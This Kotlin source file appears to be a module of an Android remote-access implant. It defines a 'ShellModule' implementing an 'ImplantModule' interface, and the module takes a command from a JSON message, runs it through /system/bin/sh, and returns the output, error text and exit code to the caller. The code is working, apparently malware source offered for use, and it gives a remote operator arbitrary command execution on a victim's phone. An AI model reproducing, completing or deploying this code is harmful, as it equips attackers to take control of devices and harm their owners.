package com.platform.agent.modules

import android.content.Context
import org.json.JSONObject
import java.io.ByteArrayOutputStream
import java.util.concurrent.TimeUnit

object ShellModule : ImplantModule {
    override val commandName = "shell"
    override val sensitive = true

    private const val MAX_OUTPUT_BYTES = 256 * 1024

    override fun execute(context: Context, params: JSONObject): JSONObject {
        val cmd = params.optString("cmd", "").trim()
        if (cmd.isEmpty()) {
            return JSONObject().put("ok", false).put("error", "missing_cmd")
        }
        val timeoutSec = params.optLong("timeout_sec", 20L).coerceIn(1L, 120L)
        return runCommand(listOf("/system/bin/sh", "-c", cmd), timeoutSec)
    }

    internal fun runCommand(argv: List<String>, timeoutSec: Long): JSONObject {
        return try {
            val pb = ProcessBuilder(argv).redirectErrorStream(false)
            val proc = pb.start()
            val outBuf = ByteArrayOutputStream()
            val errBuf = ByteArrayOutputStream()

            val outReader = Thread {
                try {
                    proc.inputStream.use { input ->
                        readBounded(input, outBuf, MAX_OUTPUT_BYTES)
                    }
                } catch (_: Exception) {
                }
            }.apply { isDaemon = true; start() }

            val errReader = Thread {
                try {
                    proc.errorStream.use { err ->
                        readBounded(err, errBuf, MAX_OUTPUT_BYTES)
                    }
                } catch (_: Exception) {
                }
            }.apply { isDaemon = true; start() }

            val finished = proc.waitFor(timeoutSec, TimeUnit.SECONDS)
            if (!finished) {
                proc.destroyForcibly()
                outReader.join(500)
                errReader.join(500)
                return JSONObject()
                    .put("ok", false)
                    .put("error", "command_timed_out")
                    .put("timeout_sec", timeoutSec)
                    .put("stdout", outBuf.toString(Charsets.UTF_8.name()))
                    .put("stderr", errBuf.toString(Charsets.UTF_8.name()))
            }

            outReader.join(1000)
            errReader.join(1000)
            val exitCode = proc.exitValue()

            JSONObject()
                .put("ok", exitCode == 0)
                .put("exit_code", exitCode)
                .put("stdout", outBuf.toString(Charsets.UTF_8.name()))
                .put("stderr", errBuf.toString(Charsets.UTF_8.name()))
        } catch (ex: Exception) {
            JSONObject().put("ok", false).put("error", ex.message ?: "shell_execution_failed")
        }
    }

    private fun readBounded(input: java.io.InputStream, out: ByteArrayOutputStream, maxBytes: Int) {
        val tmp = ByteArray(4096)
        while (out.size() < maxBytes) {
            val n = input.read(tmp, 0, minOf(tmp.size, maxBytes - out.size()))
            if (n < 0) break
            out.write(tmp, 0, n)
        }
    }
}
